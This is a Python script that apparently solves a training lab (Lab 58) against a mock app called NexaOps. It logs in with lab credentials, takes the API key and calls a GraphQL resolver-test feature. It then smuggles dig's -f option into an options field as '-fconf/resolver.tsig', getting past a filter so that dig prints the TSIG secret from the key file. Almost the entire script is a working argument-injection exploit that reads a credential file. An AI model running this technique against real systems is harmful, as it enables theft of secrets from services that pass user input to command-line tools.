#!/usr/bin/env python3
"""Lab 58 solution: read the resolver test node's TSIG secret through a dig setting with an attached file name.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in to NexaOps as marcus.chen, copies the API key from My account, lists the resolvers (and the key file signed
tests use), runs a normal resolverTest, shows that the policy refuses -f as a setting of its own, then sends
-fconf/resolver.tsig: dig reads the key file as a batch file and prints every line it runs, the secret included.
Python standard library only.
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

TEST = "query ($i: ResolverTestInput!) { resolverTest(input: $i) { command exitCode output } }"


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


def sign_in(base, username, password):
    """A browser session: the login form (with its CSRF token), then the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"', page) or re.search(r'value="([^"]+)"\s+name="csrf_token"', page)
    if not token:
        fail(f"no sign-in form at {base}/login")
    form = urllib.parse.urlencode({"username": username, "password": password, "csrf_token": token.group(1)}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    account = opener.open(f"{base}/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        fail(f"could not sign in as {username}")
    return key.group(1)


def graphql(base, key, query, variables=None):
    body = json.dumps({"query": query, "variables": variables or {}}).encode()
    req = urllib.request.Request(f"{base}/graphql", data=body, method="POST",
                                 headers={"Authorization": f"Bearer {key}", "Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as exc:
        return json.loads(exc.read() or b"{}")


def resolver_test(base, key, server, options):
    answer = graphql(base, key, TEST, {"i": {"name": "web-01.nexaops.internal", "server": server, "options": options}})
    if answer.get("errors"):
        return None, answer["errors"][0]["message"]
    return answer["data"]["resolverTest"], None


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL (default %(default)s)")
    base = parser.parse_args().url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    print("[+] signed in as marcus.chen, API key from My account")

    listed = graphql(base, key, "{ resolvers { name address keyName keyFile } }")
    if listed.get("errors"):
        fail(f"resolvers: {listed['errors'][0]['message']}")
    resolver = listed["data"]["resolvers"][0]
    print(f"[+] resolver {resolver['name']} ({resolver['address']}), signed tests use {resolver['keyFile']}")

    test, error = resolver_test(base, key, resolver["name"], ["+short"])
    if error:
        fail(f"a normal resolver test was refused: {error}")
    print(f"[+] {test['command']} -> {', '.join(test['output']) or 'no answer'}")

    _, error = resolver_test(base, key, resolver["name"], ["-f", resolver["keyFile"]])
    print(f"[+] -f {resolver['keyFile']} as two settings -> {error or 'accepted'}")

    attached = "-f" + resolver["keyFile"]
    test, error = resolver_test(base, key, resolver["name"], [attached])
    if error:
        fail(f"{attached} was refused: {error}")
    print(f"[+] {test['command']}")
    lines = [line for line in test["output"] if "<<>>" in line]
    for line in lines:
        print(f"    {line}")
    secret = next((m.group(1) for line in lines if (m := re.search(r'secret "([A-Za-z0-9+/=]+)"', line))), None)
    if not secret:
        fail("dig did not print the key file's lines")
    print(f"[+] TSIG secret of {resolver['keyName']}: {secret}")


if __name__ == "__main__":
    main()
